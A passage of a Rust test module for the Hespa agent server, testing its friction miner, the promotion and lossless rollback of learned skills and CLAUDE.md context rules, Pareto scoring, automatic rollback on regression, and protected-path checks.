use std::future::Future;
use std::path::Path;
use std::pin::Pin;
use std::process::Command as StdCommand;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use axum::body::Body;
use axum::http::{Request, StatusCode};
use chrono::{Duration as ChronoDuration, Utc};
use futures_util::{SinkExt, StreamExt};
use hespa_engine::{
    EngineCapabilities, EngineError, EngineFactory, EngineHandle, EngineHealth, LaunchConfig,
};
use hespa_proto::{
    AuthMode, ClientFrame, CreateBotSpec, CreateEvolutionCampaignSpec, EngineKind, EpistemicState,
    EventPayload, EvolutionArtifactKind, EvolutionCandidate, EvolutionCandidateStatus,
    EvolutionVariant, EvolutionVariantStatus, FrictionKind, GoalStatus, PROTOCOL_VERSION,
    ParetoStatus, PermissionBehavior, PermissionMode, ReasoningEffort, ServerFrame, SessionEvent,
    TurnUsage,
};
use serde_json::{Value, json};
use tokio::net::TcpListener;
use tokio::sync::mpsc;
use tokio_tungstenite::tungstenite::Message;
use tower::ServiceExt;
use uuid::Uuid;

use crate::db::Store;
use crate::evolution::agent_evo::{
    append_ace_delta_to_text, parse_memory_triple, parse_reflection_proposals,
    remove_ace_delta_from_text,
};
use crate::evolution::archive::{
    compute_campaign_pareto_and_cmp, parse_eval_metrics, select_hgm_parent,
    violates_protected_paths,
};
use crate::evolution::miner::mine_session_events;
use crate::evolution::pareto::classify_candidates_pareto;
use crate::manager::SessionManager;
use crate::server::build_router;

// ============================================================================
// Mock Engine Factories for Deterministic Unit & Integration Tests
// ============================================================================

type EditAction = Arc<dyn Fn(&Path) + Send + Sync>;

struct ScriptedHandle {
    tx: mpsc::Sender<EventPayload>,
    reply: String,
    edit_action: Option<EditAction>,
    workspace_path: std::path::PathBuf,
}

impl EngineHandle for ScriptedHandle {
    fn send_user_message<'life0, 'life1, 'async_trait>(
        &'life0 self,
        _delivery_id: Uuid,
        _text: &'life1 str,
    ) -> Pin<Box<dyn Future<Output = Result<(), EngineError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move {
            if let Some(ref action) = self.edit_action {
                action(&self.workspace_path);
            }
            let _ = self
                .tx
                .send(EventPayload::AssistantText {
                    text: self.reply.clone(),
                    thinking_duration_ms: None,
                })
                .await;
            let _ = self
                .tx
                .send(EventPayload::TurnComplete {
                    usage: TurnUsage::default(),
                    is_error: false,
                    result_text: Some(self.reply.clone()),
                })
                .await;
            Ok(())
        })
    }

    fn interrupt<'life0, 'async_trait>(
        &'life0 self,
    ) -> Pin<Box<dyn Future<Output = Result<(), EngineError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async { Ok(()) })
    }

    fn respond_permission<'life0, 'life1, 'async_trait>(
        &'life0 self,
        _request_id: &'life1 str,
        _behavior: PermissionBehavior,
        _input: Value,
    ) -> Pin<Box<dyn Future<Output = Result<(), EngineError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async { Ok(()) })
    }

    fn stop<'life0, 'async_trait>(
        &'life0 self,
    ) -> Pin<Box<dyn Future<Output = Result<(), EngineError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async { Ok(()) })
    }

    fn capabilities(&self) -> EngineCapabilities {
        EngineCapabilities {
            supports_streaming: true,
            supports_resume: true,
            supports_interrupt: true,
            supports_interactive_permissions: true,
        }
    }
}

struct ScriptedEngineFactory {
    spawn_count: Arc<AtomicUsize>,
    last_permissions: Arc<std::sync::Mutex<Option<PermissionMode>>>,
    reply: String,
    edit_action: Option<EditAction>,
}

impl ScriptedEngineFactory {
    fn new(reply: impl Into<String>) -> Self {
        Self {
            spawn_count: Arc::new(AtomicUsize::new(0)),
            last_permissions: Arc::new(std::sync::Mutex::new(None)),
            reply: reply.into(),
            edit_action: None,
        }
    }

    fn with_edit_action(
        reply: impl Into<String>,
        action: impl Fn(&Path) + Send + Sync + 'static,
    ) -> Self {
        Self {
            spawn_count: Arc::new(AtomicUsize::new(0)),
            last_permissions: Arc::new(std::sync::Mutex::new(None)),
            reply: reply.into(),
            edit_action: Some(Arc::new(action)),
        }
    }
}

impl EngineFactory for ScriptedEngineFactory {
    fn spawn<'life0, 'async_trait>(
        &'life0 self,
        config: LaunchConfig,
    ) -> Pin<
        Box<
            dyn Future<
                    Output = Result<
                        (Box<dyn EngineHandle>, mpsc::Receiver<EventPayload>),
                        EngineError,
                    >,
                > + Send
                + 'async_trait,
        >,
    >
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async move {
            self.spawn_count.fetch_add(1, Ordering::SeqCst);
            *self.last_permissions.lock().unwrap() = Some(config.permissions);
            let (tx, rx) = mpsc::channel(16);
            let handle: Box<dyn EngineHandle> = Box::new(ScriptedHandle {
                tx,
                reply: self.reply.clone(),
                edit_action: self.edit_action.clone(),
                workspace_path: config.workspace_path,
            });
            Ok((handle, rx))
        })
    }

    fn check_health<'life0, 'async_trait>(
        &'life0 self,
    ) -> Pin<Box<dyn Future<Output = Result<EngineHealth, EngineError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        Self: 'async_trait,
    {
        Box::pin(async {
            Ok(EngineHealth {
                binary_path: "scripted-test".to_owned(),
                version: "test".to_owned(),
                logged_in: true,
                auth_method: None,
                subscription_type: None,
            })
        })
    }
}

fn make_bot(mgr: &SessionManager, dir: &Path, name: &str, engine: EngineKind) -> (Uuid, Uuid) {
    let (bot, main) = mgr
        .create_bot(&CreateBotSpec {
            acp: None,
            name: name.to_owned(),
            engine,
            workspace_path: dir.to_string_lossy().into_owned(),
            persona: "Test engineer.".to_owned(),
            model: None,
            effort: ReasoningEffort::Default,
            auth_mode: AuthMode::Subscription,
            permissions: PermissionMode::BypassPermissions,
        })
        .unwrap();
    (bot.id, main.id)
}

fn init_git_repo(dir: &Path) {
    std::fs::create_dir_all(dir).unwrap();
    let run_git = |args: &[&str]| {
        let status = StdCommand::new("git")
            .arg("-C")
            .arg(dir)
            .args(args)
            .env("GIT_AUTHOR_NAME", "Hespa Test")
            .env("GIT_AUTHOR_EMAIL", "test@hespa.local")
            .env("GIT_COMMITTER_NAME", "Hespa Test")
            .env("GIT_COMMITTER_EMAIL", "test@hespa.local")
            .status()
            .unwrap();
        assert!(status.success(), "git {args:?} failed");
    };
    run_git(&["init", "-b", "main"]);
    std::fs::create_dir_all(dir.join("src")).unwrap();
    std::fs::create_dir_all(dir.join("tests")).unwrap();
    std::fs::write(dir.join("src/lib.txt"), "v1\n").unwrap();
    std::fs::write(dir.join("tests/eval.sh"), "#!/bin/sh\nexit 0\n").unwrap();
    run_git(&["add", "."]);
    run_git(&["commit", "-m", "initial commit"]);
}

// ============================================================================
// 1. Schema v10 Migration & Evolution DB CRUD
// ============================================================================

#[test]
fn v10_migration_is_idempotent_and_tracks_summary() {
    let tmp = tempfile::tempdir().unwrap();
    {
        let store = Store::open(tmp.path()).unwrap();
        let ws = tmp.path().join("bot-v10");
        let (bot, main) = store
            .create_bot(&CreateBotSpec {
                acp: None,
                name: "evo-bot".to_owned(),
                engine: EngineKind::ClaudeCode,
                workspace_path: ws.to_string_lossy().into_owned(),
                persona: "Evo".to_owned(),
                model: None,
                effort: ReasoningEffort::Default,
                auth_mode: AuthMode::Subscription,
                permissions: PermissionMode::BypassPermissions,
            })
            .unwrap();

        let ep = hespa_proto::FrictionEpisode {
            id: Uuid::new_v4(),
            bot_id: bot.id,
            session_id: main.id,
            kind: FrictionKind::ToolErrorRecovery,
            fingerprint: "tool:bash:deadbeef".to_owned(),
            tool_name: Some("Bash".to_owned()),
            error_summary: "command failed".to_owned(),
            recovery_summary: "fixed flags".to_owned(),
            occurrences: 1,
            mined_at: Utc::now(),
            consumed: false,
        };
        let ep1 = store.upsert_evolution_episode(&ep).unwrap();
        assert_eq!(ep1.occurrences, 1);

        // Re-upserting with same (session_id, fingerprint) deduplicates & increments occurrences.
        let ep2 = store.upsert_evolution_episode(&ep).unwrap();
        assert_eq!(ep2.id, ep1.id);
        assert_eq!(ep2.occurrences, 2);

        let summary = store.evolution_summary().unwrap();
        assert_eq!(summary.open_episodes, 1);
        assert_eq!(summary.pending_candidates, 0);
    }

    // Re-open existing v10 DB cleanly (idempotency check).
    let reopened = Store::reopen_after_drop(tmp.path()).unwrap();
    assert_eq!(reopened.evolution_summary().unwrap().open_episodes, 1);
}

// ============================================================================
// 2. Deterministic Trace Friction Miner (0 LLM tokens)
// ============================================================================

#[test]
fn deterministic_friction_miner_detects_all_four_kinds_and_deduplicates() {
    let bot_id = Uuid::new_v4();
    let session_id = Uuid::new_v4();
    let now = Utc::now();
    let mk = |seq: i64, payload: EventPayload| SessionEvent {
        seq,
        session_id,
        ts: now,
        payload,
    };

    let events = vec![
        // Single tool error + recovery -> ToolErrorRecovery
        mk(
            1,
            EventPayload::ToolCall {
                tool_use_id: "t1".to_owned(),
                tool_name: "Read".to_owned(),
                input: json!({"path": "missing.rs"}),
            },
        ),
        mk(
            2,
            EventPayload::ToolResult {
                tool_use_id: "t1".to_owned(),
                content: "ENOENT: no such file".to_owned(),
                is_error: true,
            },
        ),
        mk(
            3,
            EventPayload::ToolCall {
                tool_use_id: "t2".to_owned(),
                tool_name: "Read".to_owned(),
                input: json!({"path": "src/lib.rs"}),
            },
        ),
        mk(
            4,
            EventPayload::ToolResult {
                tool_use_id: "t2".to_owned(),
                content: "pub fn main() {}".to_owned(),
                is_error: false,
            },
        ),
        // Repeated tool error on Bash (>= 2 errors in session) -> RepeatedToolError
        mk(
            5,
            EventPayload::ToolCall {
                tool_use_id: "b1".to_owned(),
                tool_name: "Bash".to_owned(),
                input: json!({"cmd": "cargo build"}),
            },
        ),
        mk(
            6,
            EventPayload::ToolResult {
                tool_use_id: "b1".to_owned(),
                content: "error[E0433]: failed to resolve".to_owned(),
                is_error: true,
            },
        ),
        mk(
            7,
            EventPayload::ToolCall {
                tool_use_id: "b2".to_owned(),
                tool_name: "Bash".to_owned(),
                input: json!({"cmd": "cargo build"}),
            },
        ),
        mk(
            8,
            EventPayload::ToolResult {
                tool_use_id: "b2".to_owned(),
                content: "error[E0433]: failed to resolve".to_owned(),
                is_error: true,
            },
        ),
        mk(
            9,
            EventPayload::ToolCall {
                tool_use_id: "b3".to_owned(),
                tool_name: "Bash".to_owned(),
                input: json!({"cmd": "cargo build --workspace"}),
            },
        ),
        mk(
            10,
            EventPayload::ToolResult {
                tool_use_id: "b3".to_owned(),
                content: "Finished dev profile".to_owned(),
                is_error: false,
            },
        ),
        // Gate failure followed by goal achieved -> GateFailureRecovery
        mk(
            11,
            EventPayload::GoalStatusChanged {
                status: GoalStatus::Active,
                turns_used: 1,
                max_turns: 5,
                detail: "Quality gate failed (cargo clippy failed); retrying turn 2/5".to_owned(),
            },
        ),
        mk(
            12,
            EventPayload::GoalStatusChanged {
                status: GoalStatus::Achieved,
                turns_used: 2,
                max_turns: 5,
                detail: "Goal achieved (all gates passed)".to_owned(),
            },
        ),
        // User correction after AssistantText -> UserCorrection
        mk(
            13,
            EventPayload::AssistantText {
                text: "I ran npm install for the frontend.".to_owned(),
                thinking_duration_ms: None,
            },
        ),
        mk(
            14,
            EventPayload::UserMessage {
                steered: false,
                delivery_id: Uuid::new_v4(),
                text: "No, use pnpm instead of npm in this repo.".to_owned(),
                attachments: Vec::new(),
                origin: None,
            },
        ),
        // Non-correction follow-up after AssistantText -> ignored
        mk(
            15,
            EventPayload::AssistantText {
                text: "Switched to pnpm.".to_owned(),
                thinking_duration_ms: None,
            },
        ),
        mk(
            16,
            EventPayload::UserMessage {
                steered: false,
                delivery_id: Uuid::new_v4(),
                text: "Thanks, looks great!".to_owned(),
                attachments: Vec::new(),
                origin: None,
            },
        ),
    ];

    let episodes = mine_session_events(bot_id, session_id, &events);
    assert_eq!(episodes.len(), 4);
    assert!(episodes.iter().any(|e| {
        e.kind == FrictionKind::ToolErrorRecovery && e.tool_name.as_deref() == Some("Read")
    }));
    assert!(episodes.iter().any(|e| {
        e.kind == FrictionKind::RepeatedToolError && e.tool_name.as_deref() == Some("Bash")
    }));
    assert!(
        episodes
            .iter()
            .any(|e| e.kind == FrictionKind::GateFailureRecovery)
    );
    assert!(
        episodes
            .iter()
            .any(|e| e.kind == FrictionKind::UserCorrection)
    );
}

// ============================================================================
// 3. ACE Reflector, Promote & Lossless Rollback
// ============================================================================

#[tokio::test]
async fn ace_evolve_bot_verify_first_and_promote_lossless_rollback() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new(
        "Here are the proposals:\n```json\n[\n\
         {\"artifact_kind\":\"skill\",\"title\":\"Cargo Clippy Hygiene\",\"content\":\"# Cargo Clippy Hygiene\\nAlways run cargo clippy --all-targets.\",\"hypothesis\":\"Eliminates clippy gate retries\"},\n\
         {\"artifact_kind\":\"context_delta\",\"title\":\"Use pnpm\",\"content\":\"- Always run pnpm instead of npm in frontend/.\",\"hypothesis\":\"Prevents package manager mismatch\"},\n\
         {\"artifact_kind\":\"memory_fact\",\"title\":\"package_manager\",\"content\":\"frontend | package_manager | pnpm\",\"hypothesis\":\"Remembers frontend package manager\"}\n\
         ]\n```",
    ));
    let spawn_count = Arc::clone(&factory.spawn_count);
    let last_perms = Arc::clone(&factory.last_permissions);

    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    // Explicitly test manual-approval-only mode (auto_confirm = false).
    mgr.set_auto_confirm(false, false);
    let ws = tmp.path().join("ace-bot-ws");
    let (bot_id, main_sid) = make_bot(&mgr, &ws, "ace-bot", EngineKind::ClaudeCode);

    // 1. Verify-First: 0 friction episodes -> returns empty & NEVER spawns LLM!
    let empty_res = mgr.evolve_bot(bot_id).await.unwrap();
    assert!(empty_res.is_empty());
    assert_eq!(spawn_count.load(Ordering::SeqCst), 0);

    // Seed real friction events into session.
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::AssistantText {
                text: "I ran npm install.".to_owned(),
                thinking_duration_ms: None,
            },
        )
        .unwrap();
    store
        .append_event(
            main_sid,
            bot_id,
            EventPayload::UserMessage {
                steered: false,
                delivery_id: Uuid::new_v4(),
                text: "Bitte nicht npm nutzen, instead use pnpm!".to_owned(),
                attachments: Vec::new(),
                origin: None,
            },
        )
        .unwrap();

    // 2. Run evolve_bot -> spawns 1 read-only Plan turn, creates 3 candidates, marks episode consumed.
    let candidates = mgr.evolve_bot(bot_id).await.unwrap();
    assert_eq!(spawn_count.load(Ordering::SeqCst), 1);
    assert_eq!(*last_perms.lock().unwrap(), Some(PermissionMode::Plan));
    assert_eq!(candidates.len(), 3);
    assert!(
        candidates
            .iter()
            .all(|c| c.source_session_id == Some(main_sid))
    );
    assert!(
        store
            .list_evolution_episodes(Some(bot_id), true, 10)
            .unwrap()
            .is_empty()
    );

    // 3. Promote Skill -> materializes SKILL.md on disk; rollback removes it cleanly.
    let skill_cand = candidates
        .iter()
        .find(|c| c.artifact_kind == EvolutionArtifactKind::Skill)
        .unwrap();
    let promoted_skill = mgr.promote_evolution_candidate(skill_cand.id).unwrap();
    assert_eq!(promoted_skill.status, EvolutionCandidateStatus::Active);
    assert!(promoted_skill.library_item_id.is_some());
    let skill_md = ws.join(".claude/skills/cargo-clippy-hygiene/SKILL.md");
    assert!(skill_md.is_file(), "expected materialized SKILL.md");

    let rolled_skill = mgr.rollback_evolution_candidate(skill_cand.id).unwrap();
    assert_eq!(rolled_skill.status, EvolutionCandidateStatus::Retired);
    assert!(
        !skill_md.exists(),
        "rolled back skill should be detached from workspace"
    );

    // 4. Promote ContextDelta -> appends ACE block preserving existing CLAUDE.md; rollback removes ONLY block!
    let claude_md_path = ws.join("CLAUDE.md");
    let original_claude_md = std::fs::read_to_string(&claude_md_path).unwrap();
    let delta_cand = candidates
        .iter()
        .find(|c| c.artifact_kind == EvolutionArtifactKind::ContextDelta)
        .unwrap();
    let promoted_delta = mgr.promote_evolution_candidate(delta_cand.id).unwrap();
    assert_eq!(promoted_delta.status, EvolutionCandidateStatus::Active);

    let after_promote = std::fs::read_to_string(&claude_md_path).unwrap();
    assert!(after_promote.contains(original_claude_md.trim()));
    assert!(after_promote.contains("<!-- hespa:evo:"));
    assert!(after_promote.contains("Always run pnpm instead of npm"));

    let rolled_delta = mgr.rollback_evolution_candidate(delta_cand.id).unwrap();
    assert_eq!(rolled_delta.status, EvolutionCandidateStatus::Retired);
    let after_rollback = std::fs::read_to_string(&claude_md_path).unwrap();
    assert_eq!(after_rollback, original_claude_md);

    // 5. Promote MemoryFact -> stored as EpistemicState::Confirmed in memory.db.
    let mem_cand = candidates
        .iter()
        .find(|c| c.artifact_kind == EvolutionArtifactKind::MemoryFact)
        .unwrap();
    let promoted_mem = mgr.promote_evolution_candidate(mem_cand.id).unwrap();
    assert_eq!(promoted_mem.status, EvolutionCandidateStatus::Active);
    let (facts, _) = mgr.list_memory(Some(bot_id), false, 20).unwrap();
    assert!(facts.iter().any(|f| {
        f.subject == "frontend"
            && f.predicate == "package_manager"
            && f.object == "pnpm"
            && f.epistemic == EpistemicState::Confirmed
    }));
}

#[test]
fn ace_context_delta_helpers_and_parsers_are_lossless() {
    let id1 = Uuid::new_v4();
    let id2 = Uuid::new_v4();
    let base = "# MyBot\n\nHand-written instructions.\n";
    let with_one = append_ace_delta_to_text(base, id1, "Rule One", "- Do X.");
    let with_two = append_ace_delta_to_text(&with_one, id2, "Rule Two", "- Do Y.");

    // Removing id1 leaves base + id2 intact.
    let (without_one, removed1) = remove_ace_delta_from_text(&with_two, id1);
    assert!(removed1);
    assert!(without_one.contains("Hand-written instructions."));
    assert!(!without_one.contains("Rule One"));
    assert!(without_one.contains("Rule Two"));

    // Removing id2 restores original base byte-for-byte.
    let (restored, removed2) = remove_ace_delta_from_text(&without_one, id2);
    assert!(removed2);
    assert_eq!(restored, base);

    // Parser handles fallback memory triples and raw JSON arrays.
    assert_eq!(
        parse_memory_triple("a | b | c", "bot", "title"),
        ("a".to_owned(), "b".to_owned(), "c".to_owned())
    );
    assert_eq!(
        parse_memory_triple("freeform note", "bot", "title"),
        (
            "bot".to_owned(),
            "title".to_owned(),
            "freeform note".to_owned()
        )
    );
    assert_eq!(
        parse_reflection_proposals(
            r#"[{"artifact_kind":"skill","title":"T1","content":"C1","hypothesis":"H1"}]"#
        )
        .len(),
        1
    );
}

// ============================================================================
// 4. GEPA 2D Pareto & Automatic Regression Rollback
// ============================================================================

#[tokio::test]
async fn gepa_pareto_classification_and_auto_rollback_on_regression() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws = tmp.path().join("pareto-bot");
    let (bot_id, _main) = make_bot(&mgr, &ws, "pareto-bot", EngineKind::ClaudeCode);

    // Pure Pareto test: Frontier vs Dominated vs Unmeasured.
    let mk_cand = |uses: u32, clean: u32, retries: f64| EvolutionCandidate {
        id: Uuid::new_v4(),
        bot_id,
        parent_candidate_id: None,
        artifact_kind: EvolutionArtifactKind::ContextDelta,
        title: "C".to_owned(),
        content: "- rule".to_owned(),
        hypothesis: "h".to_owned(),
        evidence_summary: "e".to_owned(),
        source_session_id: None,
        status: EvolutionCandidateStatus::Active,
        pareto_status: ParetoStatus::Unmeasured,
        library_item_id: None,
        promoted_fact_id: None,
        uses,
        clean_turns: clean,
        error_turns: uses.saturating_sub(clean),
        avg_retries: retries,
        created_at: Utc::now(),
        updated_at: Utc::now(),
    };

    let c_unmeasured = mk_cand(1, 1, 0.0);
    let c_frontier_fast = mk_cand(4, 3, 0.25); // 75% clean, 0.25 retries -> Frontier
    let c_frontier_clean = mk_cand(4, 4, 1.0); // 100% clean, 1.0 retries -> Frontier
    let c_dominated = mk_cand(4, 3, 1.5); // 75% clean, 1.5 retries -> Dominated by both!

    let classified = classify_candidates_pareto(&[
        c_unmeasured.clone(),
        c_frontier_fast.clone(),
        c_frontier_clean.clone(),
        c_dominated.clone(),
    ]);
    assert_eq!(classified[0].1, ParetoStatus::Unmeasured);
    assert_eq!(classified[1].1, ParetoStatus::Frontier);
    assert_eq!(classified[2].1, ParetoStatus::Frontier);
    assert_eq!(classified[3].1, ParetoStatus::Dominated);

    // End-to-end auto-rollback test on a promoted ContextDelta!
    let cand = mgr
        .propose_evolution_candidate(&crate::evolution::agent_evo::ProposeEvolutionSpec {
            bot_id,
            source_session_id: None,
            artifact_kind: EvolutionArtifactKind::ContextDelta,
            title: "Bad Heuristic",
            content: "- Always ignore compiler errors.",
            hypothesis: "Test regression",
            evidence_summary: "synthetic",
        })
        .unwrap();
    let _ = mgr.promote_evolution_candidate(cand.id).unwrap();
    let claude_md_path = ws.join("CLAUDE.md");
    assert!(
        std::fs::read_to_string(&claude_md_path)
            .unwrap()
            .contains("Always ignore compiler errors.")
    );

    // Record 4 turns: 1 clean + 3 errors => clean_rate = 0.25 (< 0.50 with uses == 4) -> Auto-rollback!
    let _ = mgr.record_turn_outcome(bot_id, false, 0).unwrap();
    let _ = mgr.record_turn_outcome(bot_id, true, 2).unwrap();
    let _ = mgr.record_turn_outcome(bot_id, true, 1).unwrap();
    let _ = mgr.record_turn_outcome(bot_id, true, 1).unwrap();

    let after = store.get_evolution_candidate(cand.id).unwrap();
    assert_eq!(after.uses, 4);
    assert_eq!(after.clean_turns, 1);
    assert_eq!(after.error_turns, 3);
    assert_eq!(after.status, EvolutionCandidateStatus::Retired);
    assert_eq!(after.pareto_status, ParetoStatus::Regressed);

    // ACE block was automatically removed from CLAUDE.md and an Inbox notice was posted.
    assert!(
        !std::fs::read_to_string(&claude_md_path)
            .unwrap()
            .contains("Always ignore compiler errors.")
    );
    let inbox = mgr.list_postfach(false).unwrap();
    assert!(
        inbox
            .iter()
            .any(|item| item.title.contains("Auto-Rollback")
                && item.summary.contains("Bad Heuristic"))
    );
}

/// Context rules are only written into persona files Hespa manages.
#[tokio::test]
async fn context_deltas_never_write_into_a_projects_own_persona_file() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws = tmp.path().join("repo-bot");
    let (bot_id, _main) = make_bot(&mgr, &ws, "repo-bot", EngineKind::ClaudeCode);
    let own = "# Project\n\nRun `make check` before pushing.\n";
    std::fs::write(ws.join("CLAUDE.md"), own).unwrap();

    let cand = mgr
        .propose_evolution_candidate(&crate::evolution::agent_evo::ProposeEvolutionSpec {
            bot_id,
            source_session_id: None,
            artifact_kind: EvolutionArtifactKind::ContextDelta,
            title: "Use pnpm",
            content: "- Always run pnpm.",
            hypothesis: "h",
            evidence_summary: "e",
        })
        .unwrap();
    let err = mgr.promote_evolution_candidate(cand.id).unwrap_err();
    assert!(err.to_string().contains("project's own file"), "{err}");
    assert_eq!(std::fs::read_to_string(ws.join("CLAUDE.md")).unwrap(), own);
    assert_ne!(
        store.get_evolution_candidate(cand.id).unwrap().status,
        EvolutionCandidateStatus::Active
    );
}

#[tokio::test]
async fn context_deltas_follow_engine_switches_and_roll_back_from_every_persona_file() {
    let tmp = tempfile::tempdir().unwrap();
    let store = Arc::new(Store::open(tmp.path()).unwrap());
    let factory = Arc::new(ScriptedEngineFactory::new("ok"));
    let mgr = SessionManager::new(Arc::clone(&store), factory, None, "test-host".to_owned());
    let ws = tmp.path().join("switch-bot");
    let (bot_id, _main) = make_bot(&mgr, &ws, "switch-bot", EngineKind::ClaudeCode);

    let cand = mgr
        .propose_evolution_candidate(&crate::evolution::agent_evo::ProposeEvolutionSpec {
            bot_id,
            source_session_id: None,
            artifact_kind: EvolutionArtifactKind::ContextDelta,
            title: "Use pnpm",
            content: "- Always run pnpm.",
            hypothesis: "h",
            evidence_summary: "e",
        })
        .unwrap();
    mgr.promote_evolution_candidate(cand.id).unwrap();
    let claude_md = ws.join("CLAUDE.md");
    let agents_md = ws.join("AGENTS.md");
    let read = |p: &Path| std::fs::read_to_string(p).unwrap_or_default();
    assert!(read(&claude_md).contains("Always run pnpm."));

    // Switching to an engine that reads AGENTS.md carries the delta over (once).
    mgr.update_bot(
        bot_id,
        &hespa_proto::UpdateBotSpec {
            engine: Some(EngineKind::Antigravity),
            ..Default::default()
        },
    )
    .await
    .unwrap();
    let agents = read(&agents_md);
    assert_eq!(agents.matches("Always run pnpm.").count(), 1);
    assert!(agents.contains(&crate::evolution::agent_evo::ace_delta_markers(cand.id).0));
    // The old file is left as it was.
    assert!(read(&claude_md).contains("Always run pnpm."));

    // Telemetry counts the delta while the active persona file holds it ...
    mgr.record_turn_outcome(bot_id, false, 0).unwrap();
    assert_eq!(store.get_evolution_candidate(cand.id).unwrap().uses, 1);
    // ... and not once it is gone from it.
    let (stripped, removed) = remove_ace_delta_from_text(&read(&agents_md), cand.id);
    assert!(removed);
    std::fs::write(&agents_md, stripped).unwrap();
    mgr.record_turn_outcome(bot_id, true, 3).unwrap();
    let after = store.get_evolution_candidate(cand.id).unwrap();
    assert_eq!((after.uses, after.error_turns), (1, 0));

    // Switching back and forth does not duplicate the block.
    std::fs::write(
        &agents_md,
        append_ace_delta_to_text(&read(&agents_md), cand.id, "Use pnpm", "- Always run pnpm."),
    )
    .unwrap();
    for engine in [EngineKind::ClaudeCode, EngineKind::Antigravity] {
        mgr.update_bot(
            bot_id,
            &hespa_proto::UpdateBotSpec {
                engine: Some(engine),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    }
    assert_eq!(read(&claude_md).matches("Always run pnpm.").count(), 1);
    assert_eq!(read(&agents_md).matches("Always run pnpm.").count(), 1);

    // Rollback strips the block from every persona file.
    mgr.rollback_evolution_candidate(cand.id).unwrap();
    assert!(!read(&claude_md).contains("Always run pnpm."));
    assert!(!read(&agents_md).contains("Always run pnpm."));
}

#[test]
fn ace_delta_blocks_are_merged_without_duplicates() {
    use crate::evolution::agent_evo::{ace_delta_blocks, merge_ace_deltas};
    let (a, b) = (Uuid::new_v4(), Uuid::new_v4());
    let source = append_ace_delta_to_text(
        &append_ace_delta_to_text("# Bot\n", a, "A", "- a"),
        b,
        "B",
        "- b",
    );
    assert_eq!(ace_delta_blocks(&source).len(), 2);
    let target = append_ace_delta_to_text("# Bot\n\nHand-written.\n", a, "A", "- a");
    let merged = merge_ace_deltas(&target, &source).unwrap();
    assert!(merged.starts_with("# Bot\n\nHand-written.\n"));
    assert_eq!(merged.matches("- a").count(), 1);
    assert_eq!(merged.matches("- b").count(), 1);
    assert!(merge_ace_deltas(&merged, &source).is_none());
    // Unterminated or malformed markers are ignored.
    assert!(ace_delta_blocks("<!-- hespa:evo:x -->\nno end").is_empty());
    assert_eq!(
        merge_ace_deltas("", &source).map(|m| ace_delta_blocks(&m).len()),
        Some(2)
    );
}

// ============================================================================
// 5. Layer B Pure Math (HGM CMP, Pareto, Protected Paths, Eval Metrics) + Git Campaign
// ============================================================================

#[test]
fn hgm_clade_cmp_pareto_parent_selection_protected_paths_and_eval_metrics() {
    // 1. parse_eval_metrics
    assert_eq!(parse_eval_metrics(true, "all tests passed"), (true, 1.0));
    assert_eq!(parse_eval_metrics(false, "failed"), (false, 0.0));
    assert_eq!(
        parse_eval_metrics(true, "log...\nHESPA_EVAL_METRICS: {\"score\": 0.825}\ndone"),
        (true, 0.825)
    );
    assert_eq!(
        parse_eval_metrics(true, "HESPA_EVAL_METRICS: {\"score\": 4.2}"),
        (true, 1.0)
    );
    assert_eq!(
        parse_eval_metrics(false, "HESPA_EVAL_METRICS: {\"score\": -0.5}"),
        (false, 0.0)
    );

    // 2. violates_protected_paths
    let protected = vec!["tests/".to_owned(), "scripts/eval.sh".to_owned()];
    assert!(violates_protected_paths(&["src/lib.rs".to_owned()], &protected).is_none());
    assert!(violates_protected_paths(&["tests_extra.rs".to_owned()], &protected).is_none());
    assert_eq!(
        violates_protected_paths(&["tests/unit.rs".to_owned()], &protected).as_deref(),
        Some("tests/unit.rs")
    );
    assert_eq!(
        violates_protected_paths(&["./scripts/eval.sh".to_owned()], &protected).as_deref(),
        Some("./scripts/eval.sh")
    );
    assert!(violates_protected_paths(&["../escape.rs".to_owned()], &protected).is_some());

    // 3. HGM Clade Metaproductivity + Pareto + parent selection
    let camp_id = Uuid::new_v4();
    let t0 = Utc::now();
    let mk_var = |id: Uuid,
                  parent: Option<Uuid>,
                  generation: u32,
                  status: EvolutionVariantStatus,
                  score: f64,
                  duration_ms: u64,
                  secs: i64| EvolutionVariant {
        id,
        campaign_id: camp_id,
        parent_variant_id: parent,
        generation,
        branch_name: format!("hespa/evo-{generation}"),
        worktree_path: "/tmp/wt".to_owned(),
        commit_sha: Some(format!("sha-{generation}")),
        hypothesis: format!("gen {generation}"),
        diff_summary: String::new(),
        eval_passed: status == EvolutionVariantStatus::Passed,
        score,
        duration_ms,
        pareto_frontier: false,
        cmp_score: 0.0,
        status,
        eval_output: String::new(),
        created_at: t0 + ChronoDuration::seconds(secs),
    };

    // Lineage A: root_a (0.70, 500ms) -> child_a1 (0.95, 600ms) => cmp(a1)=0.95, cmp(root_a)=0.6*0.70+0.4*0.95=0.80
    // Lineage B: root_b (0.75, 400ms) -> child_b1 (FAILED, 0.0) => cmp(b1)=0.0, cmp(root_b)=0.6*0.75+0.4*0.0=0.45
    // Dominated: var_dom (0.70, 900ms) -> dominated by root_a (0.70, 500ms) and root_b (0.75, 400ms)!
    let root_a = Uuid::new_v4();
    let child_a1 = Uuid::new_v4();
